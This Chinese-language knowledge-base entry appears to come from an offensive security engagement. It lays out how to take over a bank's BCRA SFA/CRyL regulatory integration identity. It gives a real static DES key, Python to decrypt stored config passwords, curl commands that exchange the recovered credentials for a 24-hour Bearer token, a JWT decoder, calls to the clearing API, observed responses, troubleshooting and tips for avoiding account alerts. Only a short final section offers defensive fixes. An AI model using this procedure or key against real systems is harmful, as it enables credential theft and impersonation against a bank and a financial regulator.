# BCRA SFA / CRyL 监管集成身份 → 24h Bearer 令牌 → 只读监管清算接口

> 前半段（配置密文 → 明文口令）见 kb 932（PAI /pai/encriptar 未授权 DES-ECB 预言机 + 静态密钥）与 kb 629（宿主配置目录凭据泄露）。
> 本条只写「拿到口令之后」这一段：token 换取 + 业务接口验证，这是新增利用面。

## 适用面

- 银行内部部署的 BCRA SFA 集成中间件（配置目录 `/etc/docker/prod/parametros/`，
  凭据在 `MV_Cryl.yml` 的 `auth_usuario` / `auth_password`）。
- 对外服务名形如 `api.bcra.sfa`（内网 IP:443），业务前缀 `/cryl/v1/`。
- 集成身份形如 `SVC00xxxxx`，JWT 里带 `entity.code` / `entity.cuit` / `aud=Cryl`。

## 前置条件

1. 内网可路由到 `api.bcra.sfa:443`（银行内部应用主机基本都通；curl 用 `-k` 或挂正确信任链）。
2. 已取得 `MV_Cryl.yml` 中的 `auth_usuario` 与 `auth_password` 密文。
3. 持有该实例的静态 DES-ECB 8 字节密钥（`kj8hbvu4`，来源：`/pai/encriptar` 未授权预言机
   或反编译 WAR 常量），能离线把密文还原为明文。
4. **端点不要求客户端 mTLS** —— 先用 `cryl` 的 `truststore.jks`（PKCS#12）判定：
   只有 CA/对端证书、无 Key bag（`openssl pkcs12 -in truststore.jks -nokeys -info` 看不到
   `<private key>` 条目）即说明服务端只做证书 pin，不需要客户端证书。

## 第 1 步：离线还原口令（本机，不接触目标）

```python
from base64 import b64decode
from Crypto.Cipher import DES
key = b'kj8hbvu4'
ct  = b64decode('<PASSWORD_CIPHERTEXT>')          # MV_Cryl.yml 的 auth_password
pt  = DES.new(key, DES.MODE_ECB).decrypt(ct)
print(pt[:-pt[-1]].decode('latin-1'))              # PKCS#5 去填充
```

自检：先用一对已知明/密文确认密钥属于本机（不同部署可能换钥）。

## 第 2 步：向 token 端点换 JWT

```bash
cat > zz_sfa_body.txt <<'EOF'
username=SVC0034101&password=<PLAINTEXT_PASSWORD>&grant_type=password&audience=CRyL
EOF

curl -sS -k --connect-timeout 6 --max-time 15 \
  -X POST "https://api.bcra.sfa/token" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-binary "@zz_sfa_body.txt" \
  -w '\nHTTP=%{http_code} TIME=%{time_total} SIZE=%{size_download}\n'
```

成立判据：

```
HTTP=200
{"access_token":"eyJhbGciOiJSUzI1NiIs...","token_type":"Bearer","expires_in":86399}
```

注意点：
- `audience` 大小写敏感（`CRyL`，不是 `cryl`）；
- `grant_type=password`，body 必须是 `application/x-www-form-urlencoded`；
- 一次成功即可，不要重试（避免触发账号风控）。

## 第 3 步：解 JWT 确认冒用的身份

```python
import base64, json, sys
t = sys.argv[1].split('.')[1]
print(json.loads(base64.urlsafe_b64decode(t + '=' * (-len(t) % 4))))
```

关注字段：

| 字段 | 含义 | 本例 |
|---|---|---|
| `iss` | 签发方 | `https://token.bcra.sfa/` |
| `sub` / `name` | 集成身份 | `SVC0034101` |
| `aud` | 受众 | `Cryl` |
| `entity.code` / `entity.cuit` | 机构标识 | 341 / `<CUIT>` |
| `role` | 角色 | `Usuario SVC` |
| `exp - iat` | 有效期 | 86400s（24h） |

## 第 4 步：只读验证（令牌是否被业务层接受）

```bash
TOK='<access_token>'

# 4.1 健康检查
curl -sS -k -D - -H "Authorization: Bearer $TOK" -H "Accept: application/json" \
  "https://api.bcra.sfa/cryl/v1/healthcheck"

# 4.2 待清算操作（只读查询）
curl -sS -k -D - -H "Authorization: Bearer $TOK" \
  "https://api.bcra.sfa/cryl/v1/operaciones/pendientesaliquidar?CodigoEspecie=USD"
```

### 判据（最重要的一段）

- **无 401 / 403，且响应体来自业务层** = Bearer 被服务端接受，鉴权已通过。
- `503` + `{"tipoRespuesta":"Negocio"}` 或
  `{"nombre":"Cryl API","estado":"fail","motivo":"Servicio no operativo en días no hábiles"}`
  = **营业日闸门**，不是鉴权失败。换到阿根廷营业日即可取数。
- `healthcheck` 响应带 `x-jws-signature` 头（响应签名）—— 说明确实到达 BCRA 应用层。
- 负向对照：去掉 `Authorization` 头应回 401/403，证明上述差异来自令牌而非缓存。

### 实测回显（脱敏）

```
POST /token                        -> 200, expires_in=86399
GET /cryl/v1/healthcheck           -> 503, x-jws-signature: eyJ..., body: Servicio no operativo en días no hábiles
GET /cryl/v1/operaciones/pendientesaliquidar?CodigoEspecie=USD
                                   -> 503, {"mensaje":"Servicio no disponible","tipoRespuesta":"Negocio"}
```

## 限流与安全边界（务必遵守）

- 业务端点按 **1 次 / 30 分钟 / 端点** 限流，不要轮询、不要批量拉取。
- 只用 `healthcheck` 与查询类只读接口；不写、不改密、不建用户、不发起真实清算。
- token 有效期 24h，窗口内复用即可，不必重复换。
- 记录时保留时间戳与 `HTTP=`/`SIZE=`，因为「503 是业务闸」这个结论必须靠响应体区分。

## 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 400 `invalid_grant` / 401 `invalid_client` | 口令已轮换、身份被停用，或 DES 密钥不是本机密钥（先做明/密文自检） |
| 415 / body 为空 | 漏 `Content-Type: application/x-www-form-urlencoded` |
| `audience` 相关报错 | 写成 `cryl` 了，应为 `CRyL` |
| 404 | token 端点前缀不同（如 `/sfa/token`），以配置里的 auth_url 为准 |
| TLS 握手出现 CertificateRequest / 要求客户端证书 | 该环境与本文前提不同，需先取 PKCS#12 做 mTLS（见 kb 629） |
| 503 但 body 是网关 HTML/错误页 | 请求未进应用，检查 Host 头、证书信任、路径 |
| 401 只在业务接口出现而 token 正常 | 该业务另有 scope 要求，检查 JWT 的 `scope`/`role` |

## 修复建议（给防守方）

1. token 端点对集成身份强制 mTLS（客户端证书绑定到身份）；
2. 配置口令不再用静态对称密钥加密，改用 KMS/HSM 或至少每实例独立密钥；
3. 营业日闸与鉴权失败使用不同状态码/错误体，避免泄露「凭据有效」信号；
4. 对 `/token` 按身份做调用审计与异常源 IP 告警（服务账号不应从任意主机换 token）。